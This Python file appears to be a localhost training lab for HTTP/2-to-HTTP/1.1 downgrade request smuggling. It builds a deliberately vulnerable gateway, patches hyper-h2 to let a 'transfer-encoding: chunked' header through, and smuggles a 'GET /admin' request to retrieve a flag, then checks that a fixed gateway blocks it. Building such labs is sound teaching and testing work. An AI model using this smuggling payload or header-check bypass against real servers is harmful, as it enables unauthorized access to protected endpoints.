#!/usr/bin/env python3
# H2.TE 降级走私靶场：HTTP/2 前端保留 TE（chunked）普通头，
# 后端按 chunked 解析；DATA 里的 0\r\n\r\n 提前结束请求，剩余字节成为下一个请求。
# 用法：python projects/web/lab08-tecl/h2te_lab.py
# 全部只监听 127.0.0.1 临时端口，不联网。
#
# 与 h2cl_lab.py 一样，用 hyper-h2 只做帧编解码，模拟「h2 终止 + H1.1 降级」网关。
# hyper-h2 默认按 RFC 9113 拒绝 TE / transfer-encoding 头（合规实现），
# 真实攻击客户端（Burp、自定义 h2 栈）却能发出来；本靶场只放开
# transfer-encoding: chunked 这一个口子，其余连接头仍拒绝（见 _install_te_patch）。
import os
import socket
import sys
import threading

import h2.config
import h2.connection
import h2.events
import h2.utilities
from h2.exceptions import ProtocolError

FLAG = b"FLAG{h2te_smuggled}"
# 38 字节：走私的第二个请求
SMUGGLED = b"GET /admin HTTP/1.1\r\nX-Internal: 1\r\n\r\n"
# 5 字节：chunked 终止块，后端看到它就把当前请求体判为结束
TERM = b"0\r\n\r\n"
# H2TE_DUMP=1 时把网关真正发往后端的 H1.1 字节打到 stderr，便于核对报文
DUMP = os.environ.get("H2TE_DUMP") == "1"


def _install_te_patch():
    """只放开 transfer-encoding，其余 RFC 9113 头校验/规范化保持原样。

    hyper-h2 有两道闸：
      1. validate_*_headers → _reject_connection_header 直接抛错；
      2. normalize_outbound_headers → _strip_connection_headers 把逐跳头静默删掉。
    只补第 1 道的话，客户端发出的 TE 会在第 2 道被无声丢弃，后端根本收不到，
    因此这里把 _strip_connection_headers 也改成「除 transfer-encoding 外照删」。
    注意：_reject_te 管的是 `te` 头（RFC 只允许 trailers），本攻击用的是普通头
    `transfer-encoding`，不需要动它。
    """
    orig_conn = h2.utilities._reject_connection_header
    orig_strip = h2.utilities._strip_connection_headers

    def _allow_transfer_encoding(headers, flags):
        for h in headers:
            if h[0] in h2.utilities.CONNECTION_HEADERS:
                if h[0] != b"transfer-encoding":
                    raise ProtocolError(
                        f"Connection-specific header field present: {h[0]!r}."
                    )
                if h[1].strip().lower() != b"chunked":
                    raise ProtocolError(
                        f"Invalid value for transfer-encoding: {h[1]!r}"
                    )
            yield h

    def _strip_but_keep_transfer_encoding(headers, flags):
        for h in headers:
            if h[0] in h2.utilities.CONNECTION_HEADERS and h[0] != b"transfer-encoding":
                continue
            yield h

    h2.utilities._reject_connection_header = _allow_transfer_encoding
    h2.utilities._strip_connection_headers = _strip_but_keep_transfer_encoding
    return orig_conn, orig_strip


def parse_head(buf):
    end = buf.find(b"\r\n\r\n")
    if end < 0:
        return None
    head = buf[:end].decode("latin1")
    lines = head.split("\r\n")
    parts = lines[0].split(" ")
    method = parts[0] if parts else ""
    path = parts[1] if len(parts) > 1 else ""
    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip().lower()] = v.strip()
    return end, method, path, headers


def chunked_end(buf, start):
    """返回 (body_end, error)；数据不够时返回 (None, None)。"""
    p = start
    while True:
        line_end = buf.find(b"\r\n", p)
        if line_end < 0:
            return None, None
        line = buf[p:line_end]
        semi = line.find(b";")
        size_str = (line[:semi] if semi >= 0 else line).strip()
        if not size_str or any(c not in b"0123456789abcdefABCDEF" for c in size_str):
            return None, "bad-chunk-size"
        size = int(size_str, 16)
        p = line_end + 2
        if size == 0:
            if buf[p:p + 2] == b"\r\n":
                return p + 2, None
            trailer_end = buf.find(b"\r\n\r\n", p)
            if trailer_end < 0:
                return None, None
            return trailer_end + 4, None
        p += size
        if len(buf) < p + 2:
            return None, None
        if buf[p:p + 2] != b"\r\n":
            return None, "bad-chunk-crlf"
        p += 2


def h1_response(path, headers):
    if path == "/admin" and headers.get("x-internal") == "1":
        return b"200 OK", FLAG
    if path == "/":
        return b"200 OK", b"OK"
    return b"404 Not Found", b"not found"


def backend_conn(conn):
    """TE 优先的 HTTP/1.1 后端；同连接支持流水线（走私请求就靠这一点）。"""
    buf = b""
    try:
        while True:
            data = conn.recv(65536)
            if not data:
                break
            buf += data
            while True:
                h = parse_head(buf)
                if h is None:
                    break
                hdr_end, method, path, headers = h
                if not method or not path or not path.startswith("/"):
                    conn.close()
                    return
                te = headers.get("transfer-encoding", "").lower()
                if "chunked" in te:
                    body_end, err = chunked_end(buf, hdr_end + 4)
                    if err:
                        conn.sendall(
                            b"HTTP/1.1 400 Bad Request\r\nContent-Length: "
                            + str(len(err)).encode() + b"\r\n\r\n" + err.encode()
                        )
                        conn.close()
                        return
                    if body_end is None:
                        break
                else:
                    cl = int(headers.get("content-length", "0") or "0")
                    body_end = hdr_end + 4 + cl
                    if len(buf) < body_end:
                        break
                status, body = h1_response(path, headers)
                conn.sendall(
                    b"HTTP/1.1 " + status + b"\r\nContent-Length: "
                    + str(len(body)).encode() + b"\r\n\r\n" + body
                )
                buf = buf[body_end:]
                if not buf:
                    break
    except (OSError, ValueError):
        pass
    finally:
        try:
            conn.close()
        except OSError:
            pass


class Backend:
    def __init__(self):
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=backend_conn, args=(conn,), daemon=True).start()

    def close(self):
        self.sock.close()


class H2Front:
    """H2 → H1.1 降级网关。

    vulnerable=True：保留客户端普通头（含 transfer-encoding），DATA 原样拼在后面。
    vulnerable=False：删除逐跳头（含 transfer-encoding），按 DATA 长度重写 CL。
    """

    HOP_BY_HOP = {"transfer-encoding", "connection", "keep-alive",
                  "proxy-connection", "upgrade", "te"}

    def __init__(self, backend_port, vulnerable):
        self.backend_port = backend_port
        self.vulnerable = vulnerable
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=self._stream, args=(conn,), daemon=True).start()

    def _stream(self, conn):
        cfg = h2.config.H2Configuration(client_side=False, header_encoding="utf-8")
        h2c = h2.connection.H2Connection(config=cfg)
        h2c.initiate_connection()
        conn.sendall(h2c.data_to_send())
        streams = {}
        try:
            while True:
                data = conn.recv(65536)
                if not data:
                    return
                try:
                    events = h2c.receive_data(data)
                except Exception:
                    return
                for ev in events:
                    if isinstance(ev, h2.events.RequestReceived):
                        streams[ev.stream_id] = {"headers": ev.headers, "body": b""}
                    elif isinstance(ev, h2.events.DataReceived):
                        streams[ev.stream_id]["body"] += ev.data
                        h2c.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
                    elif isinstance(ev, h2.events.StreamEnded):
                        st = streams.pop(ev.stream_id, None)
                        if st is not None:
                            self._forward(h2c, ev.stream_id, st)
                out = h2c.data_to_send()
                if out:
                    conn.sendall(out)
        except OSError:
            return
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _forward(self, h2c, stream_id, st):
        headers = dict(st["headers"])
        body = st["body"]
        method = headers.get(":method", "GET")
        path = headers.get(":path", "/")
        authority = headers.get(":authority", "victim")

        lines = [f"{method} {path} HTTP/1.1", f"Host: {authority}"]
        if self.vulnerable:
            for name, value in st["headers"]:
                if name.startswith(":") or name.lower() == "host":
                    continue
                lines.append(f"{name}: {value}")
        else:
            for name, value in st["headers"]:
                lname = name.lower()
                if name.startswith(":") or lname == "host" or lname in self.HOP_BY_HOP:
                    continue
                if lname == "content-length":
                    continue
                lines.append(f"{name}: {value}")
            lines.append(f"content-length: {len(body)}")
        head = ("\r\n".join(lines) + "\r\n\r\n").encode("latin1")
        if DUMP:
            print(f"[upstream vulnerable={self.vulnerable}] {head + body!r}",
                  file=sys.stderr)

        acc = b""
        up = None
        try:
            up = socket.create_connection(("127.0.0.1", self.backend_port), timeout=1)
            up.sendall(head + body)
            up.settimeout(0.2)
            while True:
                chunk = up.recv(65536)
                if not chunk:
                    break
                acc += chunk
        except (OSError, socket.timeout):
            pass
        finally:
            if up is not None:
                try:
                    up.close()
                except OSError:
                    pass

        h2c.send_headers(stream_id, [(":status", "200"), ("content-type", "text/plain")])
        h2c.send_data(stream_id, acc, end_stream=True)

    def close(self):
        self.sock.close()


def h2_exchange(port, headers, body, timeout=2.0):
    cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    h2c = h2.connection.H2Connection(config=cfg)
    sock = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    sock.settimeout(timeout)
    h2c.initiate_connection()
    sock.sendall(h2c.data_to_send())
    sid = h2c.get_next_available_stream_id()
    h2c.send_headers(sid, headers, end_stream=False)
    h2c.send_data(sid, body, end_stream=True)
    sock.sendall(h2c.data_to_send())
    status, out = None, b""
    try:
        while True:
            data = sock.recv(65536)
            if not data:
                break
            for ev in h2c.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived):
                    status = dict(ev.headers).get(":status")
                elif isinstance(ev, h2.events.DataReceived):
                    out += ev.data
                    h2c.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
                elif isinstance(ev, h2.events.StreamEnded):
                    return status, out
    except (OSError, socket.timeout):
        pass
    finally:
        try:
            sock.close()
        except OSError:
            pass
    return status, out


def h1_exchange(port, payload):
    s = socket.create_connection(("127.0.0.1", port), timeout=1)
    s.settimeout(0.5)
    s.sendall(payload)
    out = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            out += chunk
    except (OSError, socket.timeout):
        pass
    finally:
        s.close()
    return out


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    mode = "all"
    if "--fixed" in argv:
        mode = "fixed"
    elif "--vulnerable" in argv:
        mode = "vulnerable"

    _install_te_patch()
    backend = Backend()
    bp = backend.port
    fronts = []
    failed = 0

    def check(name, ok, detail=""):
        nonlocal failed
        print(f"{'PASS' if ok else 'FAIL'} {name}" + (f" :: {detail}" if detail else ""))
        if not ok:
            failed += 1

    try:
        control = h1_exchange(bp, b"GET /admin HTTP/1.1\r\nHost: victim\r\n\r\n")
        check("v4-control: 直连后端 GET /admin 无内部头被拒",
              b"404" in control and FLAG not in control,
              control.split(b"\r\n")[0].decode("latin1"))

        headers = [
            (":method", "POST"),
            (":path", "/"),
            (":scheme", "http"),
            (":authority", "victim"),
            ("transfer-encoding", "chunked"),
        ]
        if mode in ("all", "vulnerable"):
            vuln = H2Front(bp, vulnerable=True)
            fronts.append(vuln)
            status, data = h2_exchange(vuln.port, headers, TERM + SMUGGLED)
            check("v4-exploit: H2.TE 降级保留 TE 头走私命中 /admin",
                  FLAG in data, f"status={status}")

        if mode in ("all", "fixed"):
            safe = H2Front(bp, vulnerable=False)
            fronts.append(safe)
            status, data = h2_exchange(safe.port, headers, TERM + SMUGGLED)
            check("v4-fixed: 降级删除 TE 并按 DATA 重写 CL，不产生走私",
                  status == "200" and FLAG not in data, f"status={status}")
    finally:
        for front in fronts:
            front.close()
        backend.close()

    assertions = 3 if mode == "all" else 2
    suffix = "" if mode == "all" else f"，{mode} 模式"
    if failed == 0:
        print(f"WEB_H2TE: PASS ({assertions} 断言，全绿{suffix})")
    else:
        print(f"WEB_H2TE: FAIL ({failed} 条失败)")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")
    sys.exit(main())
